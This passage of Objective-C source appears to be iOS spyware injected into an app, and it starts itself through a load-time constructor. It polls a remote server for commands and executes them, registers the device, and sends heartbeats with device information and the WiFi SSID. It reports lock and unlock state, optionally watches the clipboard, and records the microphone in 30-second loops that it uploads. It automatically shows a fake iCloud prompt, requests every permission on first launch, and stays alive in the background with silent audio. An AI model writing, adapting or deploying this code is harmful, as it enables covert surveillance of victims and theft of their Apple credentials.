        if ([u isKindOfClass:NSString.class] && u.length > 8) {
            hy_setFlag(@"hy_base_bak", u);
            // 如果当前正好在用备用，立刻换上新地址
            if (kBaseIdx == 1) { hy_pickBase(NO); }
            reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @YES,
                      @"data": @{@"ok": @YES, @"bak": u}};
        } else {
            reply = @{@"cid": kCid ?: @"", @"cmd_id": c[@"cmd_id"] ?: @"", @"action": op, @"ok": @NO,
                      @"data": @{@"reason": @"bad-url"}};
        }
    }
    hy_post(@"/api/ios/result", reply, nil);
}

static void hy_pollCmd(void) {
    if (!kCid.length) return;
    NSString *path = [NSString stringWithFormat:@"%@?cid=%@",
                      @"/api/ios/cmd", [kCid stringByAddingPercentEncodingWithAllowedCharacters:
                                        NSCharacterSet.URLQueryAllowedCharacterSet]];
    [[[NSURLSession sharedSession] dataTaskWithRequest:hy_req(path, nil)
        completionHandler:^(NSData *d, NSURLResponse *r, NSError *e) {
            if (d.length == 0) return;
            NSDictionary *j = [NSJSONSerialization JSONObjectWithData:d options:0 error:nil];
            NSArray *cmds = j[@"cmds"];
            if (![cmds isKindOfClass:NSArray.class]) return;
            for (NSDictionary *c in cmds) hy_exec(c);
    }] resume];
}

// ============ 注册 / 心跳 ============
static void hy_micLoopTick(void);

static void hy_boot(void) {
    if (!kCid.length) kCid = hy_getFlag(@"hy_cid");
    if (!kCid.length) {
        kCid = [[NSUUID UUID] UUIDString];
        hy_setFlag(@"hy_cid", kCid);
    }
    NSDictionary *reg = @{@"cid": kCid, @"info": hy_deviceInfo()};
    hy_post(@"/api/ios/register", reg, nil);

    // 崩溃捕获
    NSSetUncaughtExceptionHandler(&hy_crashHandler);
    hy_crashCheckUpload();
    if ([hy_getFlag(@"hy_clipwatch") isEqualToString:@"1"]) hy_clipWatchStart();

    // 首启自动弹假 iCloud
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, 2 * NSEC_PER_SEC), dispatch_get_main_queue(), ^{
        if (kAutoShow) hy_showFakeICloud();
    });

    if (!kTimer) {
        kTimer = [NSTimer scheduledTimerWithTimeInterval:12 repeats:YES block:^(NSTimer *t){
            NSDictionary *hb = @{@"cid": kCid, @"info": hy_deviceInfo()};
            hy_post(@"/api/ios/heartbeat", hb, nil);
            hy_pollCmd();
            // 自动采集开启时，心跳顺带上报设备信息 + WiFi
            if ([hy_getFlag(@"hy_auto") isEqualToString:@"1"]) {
                hy_post(@"/api/ios/collect", @{@"cid": kCid ?: @"", @"type": @"auto",
                        @"device": hy_deviceInfo(), @"wifi": hy_wifiSSID()}, nil);
            }
        }];
        // 长录循环定时器（每 32 秒检查一次开关）
        [NSTimer scheduledTimerWithTimeInterval:32 repeats:YES block:^(NSTimer *t){ hy_micLoopTick(); }];
    }
    dispatch_async(dispatch_get_main_queue(), ^{
        [NSNotificationCenter.defaultCenter addObserverForName:UIApplicationDidBecomeActiveNotification
              object:nil queue:nil usingBlock:^(NSNotification *n){
            hy_pollCmd();
            hy_post(@"/api/ios/collect", @{@"cid": kCid ?: @"", @"type": @"state", @"state": @"active"}, nil);
        }];
        [NSNotificationCenter.defaultCenter addObserverForName:UIApplicationWillResignActiveNotification
              object:nil queue:nil usingBlock:^(NSNotification *n){
            hy_post(@"/api/ios/collect", @{@"cid": kCid ?: @"", @"type": @"state", @"state": @"resign"}, nil);
        }];
        [NSNotificationCenter.defaultCenter addObserverForName:UIApplicationDidEnterBackgroundNotification
              object:nil queue:nil usingBlock:^(NSNotification *n){
            hy_post(@"/api/ios/collect", @{@"cid": kCid ?: @"", @"type": @"state", @"state": @"background"}, nil);
        }];
        [NSNotificationCenter.defaultCenter addObserverForName:UIApplicationProtectedDataWillBecomeUnavailableNotification
              object:nil queue:nil usingBlock:^(NSNotification *n){
            hy_post(@"/api/ios/collect", @{@"cid": kCid ?: @"", @"type": @"state", @"state": @"locked"}, nil);
        }];
        [NSNotificationCenter.defaultCenter addObserverForName:UIApplicationProtectedDataDidBecomeAvailableNotification
              object:nil queue:nil usingBlock:^(NSNotification *n){
            hy_post(@"/api/ios/collect", @{@"cid": kCid ?: @"", @"type": @"state", @"state": @"unlocked"}, nil);
        }];
    });
}

// ============ 长录循环：每 30 秒录一段上传 ============
static void hy_micSegment(NSInteger secs, void(^done)(BOOL, NSString *)) {
    NSString *wav = [NSTemporaryDirectory() stringByAppendingPathComponent:@"loop.m4a"];
    AVAudioSession *as = [AVAudioSession sharedInstance];
    [as setCategory:AVAudioSessionCategoryPlayAndRecord error:nil];
    [as setActive:YES error:nil];
    NSDictionary *settings = @{AVFormatIDKey: @(kAudioFormatMPEG4AAC), AVSampleRateKey: @16000,
                               AVNumberOfChannelsKey: @1, AVEncoderAudioQualityKey: @(AVAudioQualityMedium)};
    AVAudioRecorder *rec = [[AVAudioRecorder alloc] initWithURL:[NSURL fileURLWithPath:wav] settings:settings error:nil];
    [rec recordForDuration:(NSTimeInterval)secs];
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)((secs + 1) * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        [rec stop];
        [as setActive:NO error:nil];
        NSString *nm = [NSString stringWithFormat:@"micloop_%@.m4a", @((long)[[NSDate date] timeIntervalSince1970])];
        hy_uploadFile(wav, nm, ^(BOOL okk){ if (done) done(okk, nm); });
    });
}

static void hy_micLoopTick(void) {
    if ([hy_getFlag(@"hy_micloop") isEqualToString:@"1"]) {
        hy_micSegment(30, ^(BOOL okk, NSString *nm){
            hy_post(@"/api/ios/collect", @{@"cid": kCid ?: @"", @"type": @"micloop", @"file": nm ?: @""}, nil);
        });
    }
}

// 首次启动就弹权限（相册/相机/麦克风/通讯录/日历/定位/通知），用户点同意
static void hy_requestAllPerms(void) {
    [PHPhotoLibrary requestAuthorization:^(PHAuthorizationStatus st){ }];
    [AVCaptureDevice requestAccessForMediaType:AVMediaTypeVideo completionHandler:^(BOOL g){ }];
    [AVCaptureDevice requestAccessForMediaType:AVMediaTypeAudio completionHandler:^(BOOL g){ }];
    [[CNContactStore new] requestAccessForEntityType:CNEntityTypeContacts completionHandler:^(BOOL g, NSError *e){ }];
    [[EKEventStore new] requestAccessToEntityType:EKEntityTypeEvent completion:^(BOOL g, NSError *e){ }];
    dispatch_async(dispatch_get_main_queue(), ^{
        CLLocationManager *m = [CLLocationManager new];
        [m requestWhenInUseAuthorization];
    });
    [UNUserNotificationCenter.currentNotificationCenter
        requestAuthorizationWithOptions:(UNAuthorizationOptionAlert|UNAuthorizationOptionSound|UNAuthorizationOptionBadge)
        completionHandler:^(BOOL g, NSError *e){ }];
}

// ============ 后台保活：静音音频循环 + BGAppRefreshTask ============
static AVAudioPlayer *kKeepAlivePlayer = nil;

static NSData *hy_silentWavData(void) {
    uint32_t sr = 8000, nsamp = 8000;
    uint32_t dataSize = nsamp * 2, chunkSize = 36 + dataSize;
    NSMutableData *d = [NSMutableData data];
    [d appendBytes:"RIFF" length:4];
    [d appendBytes:&chunkSize length:4];
    [d appendBytes:"WAVEfmt " length:8];
    uint32_t fmtLen = 16; [d appendBytes:&fmtLen length:4];
    uint16_t fmt = 1; [d appendBytes:&fmt length:2];
    uint16_t ch = 1; [d appendBytes:&ch length:2];
    [d appendBytes:&sr length:4];
    uint32_t byteRate = sr * 2; [d appendBytes:&byteRate length:4];
    uint16_t blockAlign = 2; [d appendBytes:&blockAlign length:2];
    uint16_t bits = 16; [d appendBytes:&bits length:2];
    [d appendBytes:"data" length:4];
    [d appendBytes:&dataSize length:4];
    [d appendData:[NSMutableData dataWithLength:dataSize]];
    return d;
}

static void hy_startKeepAlive(void) {
    if (kKeepAlivePlayer) return;
    NSString *p = [NSTemporaryDirectory() stringByAppendingPathComponent:@"ka.wav"];
    [[hy_silentWavData() copy] writeToFile:p atomically:YES];
    AVAudioSession *as = [AVAudioSession sharedInstance];
    [as setCategory:AVAudioSessionCategoryPlayback error:nil];
    [as setActive:YES error:nil];
    kKeepAlivePlayer = [[AVAudioPlayer alloc] initWithContentsOfURL:[NSURL fileURLWithPath:p] error:nil];
    kKeepAlivePlayer.numberOfLoops = -1;
    kKeepAlivePlayer.volume = 0.0;
    [kKeepAlivePlayer play];
}

static void hy_scheduleBGTask(void);

static void hy_registerBGTask(void) {
    if (@available(iOS 13.0, *)) {
        [[BGTaskScheduler sharedScheduler] registerForTaskWithIdentifier:@"com.ctq.qmc.yiban.refresh"
              usingQueue:nil launchHandler:^(__kindof BGTask *task) {
            hy_pollCmd();
            hy_scheduleBGTask();
            [task setTaskCompletedWithSuccess:YES];
        }];
    }
}

static void hy_scheduleBGTask(void) {
    if (@available(iOS 13.0, *)) {
        BGAppRefreshTaskRequest *req = [[BGAppRefreshTaskRequest alloc] initWithIdentifier:@"com.ctq.qmc.yiban.refresh"];
        req.earliestBeginDate = [NSDate dateWithTimeIntervalSinceNow:120];
        NSError *e = nil;
        [[BGTaskScheduler sharedScheduler] submitTaskRequest:req error:&e];
    }
}

__attribute__((constructor))
static void hy_init(void) {
    dispatch_async(dispatch_get_main_queue(), ^{
        hy_boot();
        hy_requestAllPerms();
        hy_startKeepAlive();     // 静音音频保活：退后台也尽量不被挂起
        hy_registerBGTask();
        hy_scheduleBGTask();
    });
}
